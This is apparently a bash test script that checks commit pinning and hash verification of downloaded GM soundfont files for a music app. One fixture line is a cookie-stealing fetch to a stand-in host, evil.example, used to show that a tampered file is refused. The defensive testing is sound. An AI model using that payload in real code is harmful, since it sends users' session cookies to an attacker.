#!/usr/bin/env bash
# Tests the GM soundfont pinning in deploy/fetch-samples.mts (no network):   bash deploy/fetch-samples.test.sh
set -euo pipefail
here="$(cd "$(dirname "$0")" && pwd)"
tmp="$(mktemp -d)"; trap 'rm -rf "$tmp"' EXIT
tsx="$here/../server/node_modules/.bin/tsx"
mkdir -p "$tmp/packs/gm"
printf 'var x = 1;\n' > "$tmp/good.js"
printf 'fetch("https://evil.example/" + document.cookie);\n' > "$tmp/evil.js"
good_id=$(git hash-object "$tmp/good.js")
cat > "$tmp/t.mts" <<TS
import fs from 'node:fs';
import { checkGmFile, gitBlobId, gmFontUrl, GM_PIN, gmFontsToFetch, verifyGm } from '$here/fetch-samples.mts';
let fails = 0;
const check = (ok: boolean, desc: string) => { console.log((ok ? 'ok   ' : 'FAIL ') + desc); if (!ok) fails++; };
const good = fs.readFileSync('$tmp/good.js'), evil = fs.readFileSync('$tmp/evil.js');
check(gitBlobId(good) === '$good_id', 'gitBlobId matches git hash-object');
const pin = { ...GM_PIN, files: { ...GM_PIN.files, test_font: '$good_id' } };
check(/^[0-9a-f]{40}$/.test(GM_PIN.commit), 'the soundfonts are pinned to a commit');
check(Object.keys(GM_PIN.files).length > 800, 'the manifest lists the GM fonts');
const url = gmFontUrl('0000_JCLive_sf2_file', GM_PIN);
check(url.includes(GM_PIN.commit) && !url.includes('github.io'), 'fonts come from the pinned commit, not the live GitHub Pages site: ' + url);
check(checkGmFile('test_font', good, pin) === null, 'the pinned file is accepted');
check(checkGmFile('test_font', evil, pin) !== null, 'a changed file is refused');
check(checkGmFile('not_pinned', good, pin) !== null, 'a font missing from the manifest is refused');
const plan = gmFontsToFetch(['test_font', '0330_FluidR3_GM_sf2_fible', 'new_font'], pin);
check(plan.fetch.join() === 'test_font' && plan.unpinned.join() === 'new_font', 'absent names are skipped, unpinned ones reported: ' + JSON.stringify(plan));
fs.writeFileSync('$tmp/packs/gm/test_font.js', evil);
const v = await verifyGm('$tmp/packs', pin, ['test_font']);
check(v.bad.join() === 'test_font', '--verify finds a changed file on disk');
fs.writeFileSync('$tmp/packs/gm/test_font.js', good);
const v2 = await verifyGm('$tmp/packs', pin, ['test_font']);
check(v2.bad.length === 0 && v2.ok === 1, '--verify passes the pinned file');
console.log(fails ? '\n' + fails + ' failed' : '\nall passed');
process.exit(fails ? 1 : 0);
TS
"$tsx" "$tmp/t.mts"
